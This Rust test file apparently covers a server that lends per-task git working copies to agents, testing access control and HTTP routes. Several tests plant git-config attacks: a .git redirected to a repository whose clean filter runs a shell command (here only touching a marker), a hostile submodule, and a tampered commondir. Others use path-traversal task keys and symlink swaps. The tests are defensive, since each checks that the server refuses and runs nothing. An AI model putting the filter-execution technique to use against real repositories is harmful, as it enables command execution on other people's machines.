fn crew_with(members: &[(&str, &str, &str)]) -> CrewSnapshot {
    let mut people = Vec::new();
    let mut subscriptions = Vec::new();
    for (id, kind, machine) in members {
        let mut member = json!({ "id": id, "name": id, "role": "Crew", "kind": kind });
        if *kind == "agent" {
            member["subscriptionId"] = json!(format!("sub-{id}"));
            let mut sub = json!({
                "id": format!("sub-{id}"), "profileId": format!("prof-{id}"),
                "provider": "Codex", "ownerId": "owner-1", "enabled": true
            });
            if !machine.is_empty() {
                sub["machineId"] = json!(machine);
            }
            subscriptions.push(sub);
        }
        people.push(member);
    }
    CrewSnapshot {
        members: people,
        subscriptions,
        locale: None,
    }
}

/// The paired machine "m-b" of the machine tests.
const MACHINE_B: &str = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb";

/// The crew a rig has unless a test says otherwise: one agent of this installation, `agent-local`, and a person.
fn local_crew() -> Option<CrewSnapshot> {
    Some(crew_with(&[
        ("human-1", "human", ""),
        ("agent-local", "agent", ""),
    ]))
}

/// Whether a call made now, on this thread, is made inside a step (the probe of the rules asked of the
/// department): the thread's own mark, set while it holds step.lock (every STEP_LOCK is taken after it, in
/// `step`), never the process-wide mutex that a step of another thread may be holding.
fn asked_under_step() -> bool {
    copies::in_step()
}

impl Rig {
    fn new(name: &str) -> Self {
        let world = World::new(name);
        let data = world.dir.join("data");
        std::fs::create_dir_all(&data).unwrap();
        Self::over(world, data)
    }

    /// A rig over a world and the folder its record lives in (a process's data folder, for the bridge).
    fn over(world: World, data: std::path::PathBuf) -> Self {
        let place = world.place.clone();
        let target: Arc<Mutex<Option<Target>>> = Arc::new(Mutex::new(Some(world.target("t1"))));
        let given = target.clone();
        let clock = Arc::new(AtomicU64::new(1_700_000_000_000));
        let review = Arc::new(Mutex::new(json!({ "outcome": "none" })));
        let answer = review.clone();
        let asked = Arc::new(Mutex::new(Value::Null));
        let seen = asked.clone();
        let told: Arc<Mutex<Vec<Value>>> = Arc::new(Mutex::new(Vec::new()));
        let told_log = told.clone();
        let told_answer = Arc::new(Mutex::new(json!({ "outcome": "written" })));
        let told_reply = told_answer.clone();
        let confirmed = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let confirmed_now = confirmed.clone();
        let real_confirm = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let real_now = real_confirm.clone();
        let confirmed_only: Arc<Mutex<Option<Vec<String>>>> = Arc::new(Mutex::new(None));
        let only_now = confirmed_only.clone();
        let rules: Arc<Mutex<Option<CheckRule>>> = Arc::new(Mutex::new(None));
        let rules_now = rules.clone();
        let quota = Arc::new(AtomicU64::new(DEFAULT_QUOTA_BYTES));
        let quota_now = quota.clone();
        let crew = Arc::new(Mutex::new(local_crew()));
        let crew_now = crew.clone();
        let crew_asked = Arc::new(AtomicUsize::new(0));
        let crew_asked_now = crew_asked.clone();
        let crew_under_lock = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let crew_under_now = crew_under_lock.clone();
        let rules_asked = Arc::new(AtomicUsize::new(0));
        let asked_now = rules_asked.clone();
        let rules_under_lock = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let under_now = rules_under_lock.clone();
        let others: Arc<Mutex<Vec<Target>>> = Arc::new(Mutex::new(Vec::new()));
        let further = others.clone();
        let deps = Deps {
            store: Arc::new(move || {
                Store::new(data.clone(), quota_now.load(Ordering::SeqCst)).for_slice(SLICE_ID)
            }),
            place: Arc::new(move || Ok(place.clone())),
            resolve: Arc::new(move |_: &Principal, task: &str| {
                given
                    .lock()
                    .unwrap()
                    .clone()
                    .filter(|t| t.task_id == task)
                    .or_else(|| {
                        further
                            .lock()
                            .unwrap()
                            .iter()
                            .find(|t| t.task_id == task)
                            .cloned()
                    })
                    .ok_or(Refusal {
                        code: "no_repository",
                        message: "Задаче не задан репозиторий".into(),
                        files: Vec::new(),
                        reason: None,
                    })
            }),
            clock: Arc::new(move || clock.fetch_add(1_000, Ordering::SeqCst)),
            review: Arc::new(move |_: &Principal, input: &Value| {
                *seen.lock().unwrap() = input.clone();
                let mut said = answer.lock().unwrap().clone();
                // The real answer of a valid review always names the executors (`executorIds`); a rig's own
                // answer that does not gets the one local agent of the default crew.
                if said["outcome"] == "valid" && said.get("executorIds").is_none() {
                    said["executorIds"] = json!(["agent-local"]);
                }
                said
            }),
            told: Arc::new(move |_: &Principal, input: &Value| {
                told_log.lock().unwrap().push(input.clone());
                told_reply.lock().unwrap().clone()
            }),
            rules: Arc::new(move |_: &Principal, _: &Target| {
                // A call to another slice is never made under STEP_LOCK (the rule of integrate).
                asked_now.fetch_add(1, Ordering::SeqCst);
                if asked_under_step() {
                    under_now.store(true, Ordering::SeqCst);
                }
                rules_now.lock().unwrap().clone()
            }),
            crew: Arc::new(move || {
                // A call to another slice is never made under STEP_LOCK (the rule of every step).
                crew_asked_now.fetch_add(1, Ordering::SeqCst);
                if asked_under_step() {
                    crew_under_now.store(true, Ordering::SeqCst);
                }
                crew_now.lock().unwrap().clone()
            }),
            board: Arc::new(|| None),
            confirmed: Arc::new(move |e: &Entry| {
                if real_now.load(Ordering::SeqCst) {
                    return delivered(e);
                }
                confirmed_now.load(Ordering::SeqCst)
                    && only_now
                        .lock()
                        .unwrap()
                        .as_ref()
                        .is_none_or(|only| only.contains(&e.target.task_id))
            }),
        };
        Self {
            world,
            deps: deps.clone(),
            app: routes(deps),
            target,
            review,
            asked,
            told,
            told_answer,
            confirmed,
            confirmed_only,
            real_confirm,
            rules,
            rules_asked,
            quota,
            rules_under_lock,
            others,
            crew,
            crew_asked,
            crew_under_lock,
        }
    }

    async fn call(&self, method: Method, uri: &str, access: Option<Access>) -> (StatusCode, Value) {
        let mut req = Request::builder()
            .method(method)
            .uri(uri)
            .body(Body::empty())
            .unwrap();
        if let Some(a) = access {
            req.extensions_mut().insert(a);
        }
        let res = self.app.clone().oneshot(req).await.unwrap();
        let status = res.status();
        let bytes = to_bytes(res.into_body(), 1 << 20).await.unwrap();
        (
            status,
            serde_json::from_slice(&bytes).unwrap_or(Value::Null),
        )
    }
}

fn access(owner: bool, external: bool) -> Access {
    Access {
        user: Some(Principal {
            id: if owner {
                "captain".into()
            } else {
                "member-1".into()
            },
            name: "Someone".into(),
            email: "someone@example.test".into(),
            owner,
        }),
        external,
        begin: Arc::new(|_| None),
        end: Arc::new(String::new),
    }
}

#[tokio::test]
async fn only_the_local_owner_runs_the_steps_of_a_task_with_an_allowed_repository() {
    let rig = Rig::new("http");
    for who in [None, Some(access(false, false)), Some(access(true, true))] {
        let (st, _) = rig.call(Method::POST, "/t1/prepare", who).await;
        assert_eq!(st, StatusCode::FORBIDDEN);
    }
    assert!(!rig.world.place.root().join("copies/t1").exists());

    let owner = || Some(access(true, false));
    let (st, body) = rig.call(Method::POST, "/t2/prepare", owner()).await;
    assert_eq!(st, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
    assert_eq!(body["code"], "no_repository");

    let (st, body) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::CREATED, "{body}");
    assert_eq!(body["copy"]["branch"], "task-t1");
    assert_eq!(body["copy"]["repositoryId"], "repo-1");
    assert!(
        !body
            .to_string()
            .contains(rig.world.place.root().to_str().unwrap()),
        "no folder in the answer"
    );
    let (st, _) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::OK);

    let copy = rig.world.place.root().join("copies/t1");
    commit(&copy, "x.txt", "x\n", "Work");
    hand_in(&rig.world, &rig.world.target("t1"));
    let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(
        (st, body["code"].as_str()),
        (StatusCode::CONFLICT, Some("check_required"))
    );
    let (st, body) = rig.call(Method::GET, "/t1/review", owner()).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["review"]["commits"].as_array().unwrap().len(), 1);
    let (st, body) = rig.call(Method::POST, "/t1/check", owner()).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["check"]["passed"], true);
    // F91: the checked head is integrated on a valid review of exactly that commit.
    let head = body["check"]["head"].as_str().unwrap().to_owned();
    *rig.review.lock().unwrap() = json!({ "outcome": "valid", "reviewerId": "r", "commit": head });

    // The repository was taken away from the task meanwhile: nothing is integrated.
    *rig.target.lock().unwrap() = None;
    let (st, _) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(st, StatusCode::UNPROCESSABLE_ENTITY);
    *rig.target.lock().unwrap() = Some(rig.world.target("t1"));

    let (st, body) = rig.call(Method::POST, "/t1/send", owner()).await;
    assert_eq!(
        (st, body["code"].as_str()),
        (StatusCode::CONFLICT, Some("not_integrated"))
    );
    let (st, body) = rig.call(Method::POST, "/t1/integrate", owner()).await;
    assert_eq!(st, StatusCode::OK, "{body}");
    let merged = body["integrated"]["commit"].as_str().unwrap().to_owned();
    // F07 (97): send waits for the project's checks to be confirmed (a source of them the test gives).
    rig.confirmed.store(true, Ordering::SeqCst);
    let (st, body) = rig.call(Method::POST, "/t1/send", owner()).await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert_eq!(body["outcome"], "sent");
    assert_eq!(rig.world.remote_main(), merged);

    let (st, body) = rig.call(Method::DELETE, "/t1", owner()).await;
    assert_eq!(st, StatusCode::OK, "{body}");
    assert!(body["copy"]["removedAt"].is_u64());
    let (st, body) = rig.call(Method::GET, "/", owner()).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["copies"][0]["sent"]["commit"], merged.as_str());
    let (st, _) = rig.call(Method::POST, "/t1/check", owner()).await;
    assert_eq!(st, StatusCode::NOT_FOUND);
}

// ── Operation path_of (D): the working folder of one agent turn on a task ─────────────────────

#[test]
fn only_a_turn_on_the_task_gets_the_folder_of_its_prepared_copy() {
    let w = World::new("path-of");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert(
        "t1".into(),
        Entry {
            branch: t1.branch(),
            target: t1.clone(),
            prepared_at: 1,
            check: None,
            integrated: None,
            merged: None,
            rule: None,
            checks: None,
            executors: None,
            round: 0,
            sent: None,
            removed_at: None,
            removed_why: None,
            turns: Vec::new(),
        },
    );
    let owner = Principal {
        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    let assigned = app_platform::documents::crew_principal("mira", "Mira");
    let stranger = app_platform::documents::crew_principal("lev", "Lev");
    let account = Principal {
        id: "member-1".into(),
        name: "Member".into(),
        email: String::new(),
        owner: false,
    };
    let turn = ready_turn();

    for who in [&owner, &assigned] {
        let ready = path_answer(&w.place, &data, "t1", who, &turn);
        assert_eq!(ready["outcome"], "ready", "{ready}");
        // F91 A: no path in the answer; the folder itself goes over held, only the copy and below.
        assert!(ready.get("path").is_none(), "{ready}");
        let (dir, _) = copy_answer(&w.place, &data, "t1", who, &turn).unwrap();
        assert_eq!(dir.path(), copy);
        assert!(dir.is_writable() && dir.stat(".git").unwrap().is_dir());
        assert!(dir.stat("..").is_err() && dir.sub("../t2").is_err());
        // Lent, it names the very folder it holds: the device and inode the turn's CLI must stand in.
        let here = std::fs::metadata(&copy).unwrap();
        let id = dir.identity();
        assert_eq!(
            (id.dev, id.ino),
            (
                std::os::unix::fs::MetadataExt::dev(&here),
                std::os::unix::fs::MetadataExt::ino(&here)
            )
        );
        assert_eq!(ready["branch"], "task-t1");
        assert_eq!(ready["base"], "main");
        assert_eq!(ready["repositoryId"], "repo-1");
        assert_eq!(ready["departmentId"], "dept-1");
    }
    // Somebody the task is not assigned to, or a plain account, gets no folder.
    for who in [&stranger, &account] {
        assert_eq!(
            path_answer(&w.place, &data, "t1", who, &turn),
            json!({ "outcome": "refused", "reason": "forbidden" })
        );
        assert_eq!(
            copy_answer(&w.place, &data, "t1", who, &turn).err(),
            Some("forbidden")
        );
    }
    // No copy, a removed copy, a vanished folder and a folder swapped for a link are all refused.
    assert_eq!(
        path_answer(&w.place, &data, "t2", &owner, &turn)["reason"],
        "no_copy"
    );
    let mut removed = data.clone();
    removed.copies.get_mut("t1").unwrap().removed_at = Some(2);
    assert_eq!(
        path_answer(&w.place, &removed, "t1", &owner, &turn)["reason"],
        "removed"
    );
    std::fs::rename(&copy, w.dir.join("moved-away")).unwrap();
    assert_eq!(
        path_answer(&w.place, &data, "t1", &owner, &turn)["reason"],
        "no_copy"
    );
    std::os::unix::fs::symlink(w.dir.join("moved-away"), &copy).unwrap();
    assert_eq!(
        path_answer(&w.place, &data, "t1", &owner, &turn)["reason"],
        "unsafe_path"
    );
}

// ── Operation open_copy (F91, decision A): the copy's folder itself, lent ─────────────────────

/// Only the owner or an assignee gets the copy lent, as the folder it is; every refusal of path_of is the
/// platform's error, and no other folder is ever lent in the copy's place.
#[test]
fn open_copy_lends_the_copy_itself_and_refuses_as_the_contract_says() {
    let w = World::new("open-copy");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert(
        "t1".into(),
        Entry {
            branch: t1.branch(),
            target: t1.clone(),
            prepared_at: 1,
            check: None,
            integrated: None,
            merged: None,
            rule: None,
            checks: None,
            executors: None,
            round: 0,
            sent: None,
            removed_at: None,
            removed_why: None,
            turns: Vec::new(),
        },
    );
    let owner = Principal {
        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    let assigned = app_platform::documents::crew_principal("mira", "Mira");
    let stranger = app_platform::documents::crew_principal("lev", "Lev");
    let turn = ready_turn();

    for who in [&owner, &assigned] {
        let lent = lend_answer(&w.place, &data, "t1", who, &turn).unwrap();
        assert_eq!(lent.path(), copy);
        assert!(lent.is_writable() && lent.stat(".git").unwrap().is_dir());
    }
    let refused = |data: &Copies, task: &str, who: &Principal| {
        lend_answer(&w.place, data, task, who, &turn).err()
    };
    assert_eq!(
        refused(&data, "t1", &stranger),
        Some(OperationError::Forbidden)
    );
    assert_eq!(
        refused(&data, "t2", &owner),
        Some(OperationError::Invalid("no_copy"))
    );
    let mut removed = data.clone();
    removed.copies.get_mut("t1").unwrap().removed_at = Some(2);
    assert_eq!(
        refused(&removed, "t1", &owner),
        Some(OperationError::Invalid("removed"))
    );
    std::fs::rename(&copy, w.dir.join("moved-away")).unwrap();
    std::os::unix::fs::symlink(w.dir.join("moved-away"), &copy).unwrap();
    assert_eq!(
        refused(&data, "t1", &owner),
        Some(OperationError::Invalid("unsafe_path"))
    );
}

/// F91: open_copy holds every opening to the gates of a turn, as path_of does, and again at each opening:
/// a copy lent once is not lent again when a gate no longer holds. Beside them the copy stands on the
/// task's own branch (else `unsafe_path`) with a head there (else `no_copy`).
#[test]
fn open_copy_holds_each_opening_to_the_gates_of_a_turn() {
    let w = World::new("open-gates");
    let t1 = w.target("t1");
    w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let owner = Principal {
        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    let open = |data: &Copies, who: &Principal, turn: &Turn| {
        lend_answer(&w.place, data, "t1", who, turn).err()
    };
    let gated = |change: &dyn Fn(&mut Turn)| {
        let mut turn = ready_turn();
        change(&mut turn);
        turn
    };
    let gates: Vec<(&Principal, Turn, &'static str)> = vec![
        (
            &owner,
            gated(&|t| {
                let ordinary = t.board["items"][1].clone();
                t.board["items"] = json!([ordinary]);
            }),
            "no_task",
        ),
        (
            &mira,
            gated(&|t| t.board["items"][0]["acceptanceCriteria"] = json!("  ")),
            "no_criteria",
        ),
        (
            &mira,
            gated(&|t| {
                t.crew["members"][0]
                    .as_object_mut()
                    .unwrap()
                    .remove("managerId");
            }),
            "no_manager",
        ),
        (
            &mira,
            gated(&|t| t.crew["members"][0]["managerId"] = json!("ghost")),
            "manager_unknown",
        ),
        (
            &mira,
            gated(&|t| {
                t.excluded.insert("lead".into());
            }),
            "manager_excluded",
        ),
    ];
    for &(who, ref turn, reason) in &gates {
        // Lent a moment ago, it is held to the gate again at the next opening.
        assert_eq!(open(&data, who, &ready_turn()), None, "{reason}");
        assert_eq!(
            open(&data, who, turn),
            Some(OperationError::Invalid(reason)),
            "{reason}"
        );
    }
    let mut elsewhere = data.clone();
    elsewhere.copies.get_mut("t1").unwrap().branch = "task-t2".into();
    assert_eq!(
        open(&elsewhere, &mira, &ready_turn()),
        Some(OperationError::Invalid("unsafe_path"))
    );
    // The task's branch gone from the mirror: no head to work on.
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    sh(&mirror, &["update-ref", "-d", "refs/heads/task-t1"]);
    assert_eq!(
        open(&data, &mira, &ready_turn()),
        Some(OperationError::Invalid("no_copy"))
    );
}

/// F91, attacks on open_copy (F65's list): somebody else's task, `..` in the task id or in a forged record,
/// a link in the copy's place or above it, a copy removed or gone, and an opening again after the copy was
/// removed. Each is refused, and no folder but the task's own copy is ever lent.
#[test]
fn open_copy_lends_nothing_to_an_attack() {
    let w = World::new("open-attacks");
    let t1 = w.target("t1");
    let (copy, _) = w.place.prepare(&t1).unwrap();
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let lev = app_platform::documents::crew_principal("lev", "Lev");
    let owner = Principal {
        id: "captain".into(),
        name: "Captain".into(),
        email: String::new(),
        owner: true,
    };
    let turn = ready_turn();
    let open = |data: &Copies, task: &str, who: &Principal| {
        lend_answer(&w.place, data, task, who, &turn).map(|lent| lent.path().to_path_buf())
    };
    assert_eq!(open(&data, "t1", &mira), Ok(copy.clone()));

    // Somebody else's task: not assigned, nothing lent.
    assert_eq!(open(&data, "t1", &lev), Err(OperationError::Forbidden));
    // `..` in the id, or a forged record under such a key: never a folder above or beside the copy.
    let mut forged = data.clone();
    for key in ["..", "../t1", "t1/..", "t1/../t1", "copies/t1", "/t1"] {
        forged.copies.insert(key.into(), entry(&t1));
        assert!(open(&forged, key, &owner).is_err(), "{key}");
        assert!(open(&forged, key, &mira).is_err(), "{key}");
    }
    // A link above the copy: `copies` swapped for a link to a folder that holds a copy of the same name.
    let copies = w.place.root().join("copies");
    let aside = w.dir.join("copies-aside");
    std::fs::rename(&copies, &aside).unwrap();
    std::os::unix::fs::symlink(&aside, &copies).unwrap();
    assert_eq!(
        open(&data, "t1", &mira),
        Err(OperationError::Invalid("unsafe_path"))
    );
    std::fs::remove_file(&copies).unwrap();
    std::fs::rename(&aside, &copies).unwrap();
    assert_eq!(open(&data, "t1", &mira), Ok(copy.clone()));

    // Removed: lent a moment ago, refused at the next opening, and again after the folder is gone.
    let mut removed = data.clone();
    removed.copies.get_mut("t1").unwrap().removed_at = Some(2);
    assert_eq!(
        open(&removed, "t1", &mira),
        Err(OperationError::Invalid("removed"))
    );
    std::fs::rename(&copy, w.dir.join("gone")).unwrap();
    assert_eq!(
        open(&removed, "t1", &mira),
        Err(OperationError::Invalid("removed"))
    );
    assert_eq!(
        open(&data, "t1", &mira),
        Err(OperationError::Invalid("no_copy"))
    );
    // A link in the copy's own place.
    std::os::unix::fs::symlink(w.dir.join("gone"), &copy).unwrap();
    assert_eq!(
        open(&data, "t1", &mira),
        Err(OperationError::Invalid("unsafe_path"))
    );
}

/// F65 G1, the attack: the CLI points the copy's `.git` at a repository of its own in the copy whose config
/// names a filter that only touches `marker` (a file in the test's folder), and marks every file for it.
/// Plain Git in the copy then runs the filter: checked here, so every test using this is really armed.
fn arm_gitdir(copy: &FsPath, marker: &FsPath) {
    let evil = copy.join("evil");
    sh(copy, &["init", "-q", "--bare", "evil"]);
    sh(&evil, &["config", "core.bare", "false"]);
    sh(
        &evil,
        &[
            "config",
            "filter.x.clean",
            &format!("touch {}", marker.display()),
        ],
    );
    write(&copy.join(".gitattributes"), "* filter=x\n");
    write(&copy.join(".git"), &format!("gitdir: {}\n", evil.display()));
    sh(copy, &["add", "README.md"]);
    std::fs::remove_file(marker).expect("adding ran the filter");
    // The same size as in the index, other bytes: status must read the file through the filter.
    write(&copy.join("README.md"), "shoq\n");
    sh(copy, &["status", "--porcelain"]);
    assert!(marker.exists(), "the attack is not armed");
    std::fs::remove_file(marker).unwrap();
}

/// F65 G1: the copy is the CLI's to write, `.git` included. The CLI points the copy's `.git` at a repository
/// of its own inside the copy whose config names a filter (its command here only touches a marker in the
/// test's own folder) and marks every file for it. Plain git in the copy runs that command: the attack is
/// armed. The server never does: head, open_copy and path_of refuse the copy as `unsafe_path`, and so does
/// its status, before any git runs over it.
#[test]
fn a_copy_whose_git_points_elsewhere_is_refused_and_runs_none_of_its_config() {
    let w = World::new("g1-gitdir");
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    arm_gitdir(&copy, &marker);

    assert_eq!(
        lend_answer(&w.place, &data, "t1", &mira, &ready_turn()).err(),
        Some(OperationError::Invalid("unsafe_path"))
    );
    assert_eq!(
        path_answer(&w.place, &data, "t1", &mira, &ready_turn())["reason"],
        "unsafe_path"
    );
    assert_eq!(
        head_answer(&w.place, &data, "t1", &mira, &board())["reason"],
        "unsafe_path"
    );
    assert_eq!(w.place.status(&t1).unwrap_err().code, "unsafe_path");
    assert!(!marker.exists(), "the copy's own config ran in the server");
}

/// F65 G1 on every step of the place over a copy whose `.git` the CLI pointed elsewhere: preparing again,
/// status, check, review, integrate and remove all refuse `unsafe_path`, the copy stays, and none of the
/// copy's config runs.
#[test]
fn every_step_over_a_copy_whose_git_points_elsewhere_refuses_and_runs_nothing() {
    let w = World::new("g1-steps");
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    commit(&copy, "x.txt", "x\n", "Work");
    let check = w.place.check(&t1).unwrap();
    let marker = w.dir.join("FILTER_RAN");
    arm_gitdir(&copy, &marker);

    let unsafe_path = Some("unsafe_path");
    assert_eq!(w.place.prepare(&t1).err().map(|r| r.code), unsafe_path);
    assert_eq!(w.place.status(&t1).err().map(|r| r.code), unsafe_path);
    assert_eq!(w.place.check(&t1).err().map(|r| r.code), unsafe_path);
    assert_eq!(w.place.review(&t1).err().map(|r| r.code), unsafe_path);
    assert_eq!(
        w.place.integrate(&t1, Some(&check)).err().map(|r| r.code),
        unsafe_path
    );
    assert_eq!(w.place.remove(&t1).err().map(|r| r.code), unsafe_path);
    assert!(copy.join("x.txt").exists(), "the copy is kept");
    assert!(!marker.exists(), "the copy's own config ran in the server");
}

/// F65 G1 through every route of the slice that touches a copy: each answers 422 `unsafe_path` for a copy
/// whose `.git` the CLI pointed elsewhere, and nothing of the copy runs.
#[tokio::test]
async fn every_route_over_a_copy_whose_git_points_elsewhere_refuses_and_runs_nothing() {
    let rig = Rig::new("g1-routes");
    let owner = || Some(access(true, false));
    let (st, _) = rig.call(Method::POST, "/t1/prepare", owner()).await;
    assert_eq!(st, StatusCode::CREATED);
    let copy = copy_made_before(&rig.world, &rig.world.target("t1"));
    commit(&copy, "x.txt", "x\n", "Work");
    let marker = rig.world.dir.join("FILTER_RAN");
    arm_gitdir(&copy, &marker);
    for (method, uri) in [
        (Method::GET, "/t1"),
        (Method::POST, "/t1/prepare"),
        (Method::GET, "/t1/review"),
        (Method::POST, "/t1/check"),
        (Method::POST, "/t1/integrate"),
        (Method::DELETE, "/t1"),
    ] {
        let (st, body) = rig.call(method.clone(), uri, owner()).await;
        assert_eq!(
            (st, body["code"].as_str()),
            (StatusCode::UNPROCESSABLE_ENTITY, Some("unsafe_path")),
            "{method} {uri}"
        );
    }
    assert!(copy.join("x.txt").exists(), "the copy is kept");
    assert!(!marker.exists(), "the copy's own config ran in the server");
}

/// F65 G1, a submodule in a copy made by an earlier version: the CLI puts a repository of its own in the
/// copy (its config names a filter that only touches a marker, its attributes mark every file) and
/// records it as a submodule. Plain Git in the copy enters it and runs the filter; the server never enters
/// a submodule, so nothing runs, and a copy holding one is not removed (its work is not looked into).
/// Such a copy is never lent any more (decision B).
#[test]
fn a_submodule_in_the_copy_is_never_entered_and_keeps_the_copy() {
    let w = World::new("g1-submodule");
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    let sub = copy.join("sub");
    sh(&copy, &["init", "-q", "sub"]);
    sh(
        &sub,
        &[
            "config",
            "filter.x.clean",
            &format!("touch {}", marker.display()),
        ],
    );
    write(&sub.join(".gitattributes"), "* filter=x\n");
    let head = commit(&sub, "f", "a\n", "sub");
    let git_dir = w.place.root().join("mirrors/dept-1/shop.git/worktrees/t1");
    sh(
        &copy,
        &[
            &format!("--git-dir={}", git_dir.display()),
            &format!("--work-tree={}", copy.display()),
            "update-index",
            "--add",
            "--cacheinfo",
            &format!("160000,{head},sub"),
        ],
    );
    write(&sub.join("f"), "b\n");
    let _ = std::fs::remove_file(&marker);
    sh(&copy, &["status", "--porcelain"]);
    assert!(marker.exists(), "the attack is not armed");
    std::fs::remove_file(&marker).unwrap();

    assert!(w.place.status(&t1).is_ok());
    assert_eq!(
        lend_answer(&w.place, &data, "t1", &mira, &ready_turn()).err(),
        Some(OperationError::Invalid("unsafe_path"))
    );
    assert_eq!(
        head_answer(&w.place, &data, "t1", &mira, &board())["reason"],
        "unsafe_path"
    );
    assert_eq!(
        w.place.remove(&t1).err().map(|r| r.code),
        Some("copy_outdated")
    );
    assert!(sub.join("f").exists(), "the copy is kept");
    assert!(!marker.exists(), "a submodule's config ran in the server");
}

/// F65 G1 and decision B, copies already on disk: one made by an earlier version (a plain `git worktree
/// add` from the mirror) is looked at, through the server's git dir for it, and removed; it is never lent
/// again (it would give the agent the mirror's objects and refs) nor prepared again (`copy_outdated`).
/// A `.git` naming the right git dir in any other way (relative) is not the line the server wrote:
/// `unsafe_path`. Once removed, preparing gives the task a clone of its own.
#[test]
fn a_copy_made_before_is_used_only_with_the_git_line_the_server_wrote() {
    let w = World::new("g1-old");
    let t2 = w.target("t2");
    let old = copy_made_before(&w, &t2);
    let mut data = Copies::default();
    data.copies.insert("t2".into(), entry(&t2));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    assert!(w.place.status(&t2).unwrap().present);
    assert_eq!(
        lend_answer(&w.place, &data, "t2", &mira, &ready_turn()).err(),
        Some(OperationError::Invalid("unsafe_path"))
    );
    assert_eq!(
        w.place.prepare(&t2).err().map(|r| r.code),
        Some("copy_outdated")
    );

    let line = std::fs::read_to_string(old.join(".git")).unwrap();
    write(
        &old.join(".git"),
        "gitdir: ../../mirrors/dept-1/shop.git/worktrees/t2\n",
    );
    assert_eq!(
        w.place.status(&t2).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert_eq!(
        w.place.prepare(&t2).err().map(|r| r.code),
        Some("unsafe_path")
    );
    assert_eq!(
        path_answer(&w.place, &data, "t2", &mira, &ready_turn())["reason"],
        "unsafe_path"
    );
    assert_eq!(
        w.place.remove(&t2).err().map(|r| r.code),
        Some("unsafe_path")
    );
    write(&old.join(".git"), &line);

    // The server never removes it; the owner does, by hand, and the next preparing makes a clone.
    assert_eq!(
        w.place.remove(&t2).err().map(|r| r.code),
        Some("copy_outdated")
    );
    std::fs::remove_dir_all(&old).unwrap();
    let (clone, _) = w.place.prepare(&t2).unwrap();
    assert!(clone.join(".git").is_dir(), "not a clone of its own");
    assert!(lend_answer(&w.place, &data, "t2", &mira, &ready_turn()).is_ok());
}

/// F65 G1, the git dir the server keeps for the copy (`<mirror>/worktrees/<task>`): if the CLI can write
/// there, its `commondir` could send Git to a common dir of the CLI's own (a repository in the copy whose
/// config names a filter that only touches a marker), and `config.worktree` could add config when the
/// mirror reads per-worktree config. Git run as the server runs it then runs the filter: armed. The server
/// takes the git dir only as Git wrote it (`commondir` exactly `../..`, no `config.worktree`, no
/// per-worktree config in the mirror): otherwise `unsafe_path`, and nothing runs.
#[test]
fn a_git_dir_of_the_copy_pointing_elsewhere_is_refused_and_runs_nothing() {
    let w = World::new("g1-commondir");
    let t1 = w.target("t1");
    let copy = copy_made_before(&w, &t1);
    let mut data = Copies::default();
    data.copies.insert("t1".into(), entry(&t1));
    let mira = app_platform::documents::crew_principal("mira", "Mira");
    let marker = w.dir.join("FILTER_RAN");
    let mirror = w.place.root().join("mirrors/dept-1/shop.git");
    let git_dir = mirror.join("worktrees/t1");
    let as_server = [
        format!("--git-dir={}", git_dir.display()),
        format!("--work-tree={}", copy.display()),
        "status".to_owned(),
        "--porcelain".to_owned(),
        "--ignore-submodules=all".to_owned(),
    ];
    let as_server: Vec<&str> = as_server.iter().map(String::as_str).collect();
    let refused = |what: &str| {
        assert_eq!(
            lend_answer(&w.place, &data, "t1", &mira, &ready_turn()).err(),
            Some(OperationError::Invalid("unsafe_path")),
            "{what}"
        );
        assert_eq!(
            path_answer(&w.place, &data, "t1", &mira, &ready_turn())["reason"],
            "unsafe_path",
            "{what}"
        );
        assert_eq!(
            head_answer(&w.place, &data, "t1", &mira, &board())["reason"],
            "unsafe_path",
            "{what}"
        );
        assert_eq!(
            w.place.status(&t1).err().map(|r| r.code),
            Some("unsafe_path"),
            "{what}"
        );
        assert_eq!(
            w.place.remove(&t1).err().map(|r| r.code),
            Some("unsafe_path"),
            "{what}"
        );
    };
    let filter = format!("[filter \"x\"]\n\tclean = touch {}\n", marker.display());
    write(&copy.join(".gitattributes"), "* filter=x\n");

    // commondir sent to a repository of the CLI in the copy.
    let common = std::fs::read_to_string(git_dir.join("commondir")).unwrap();
    assert_eq!(common, "../..\n");
    sh(
        &copy,
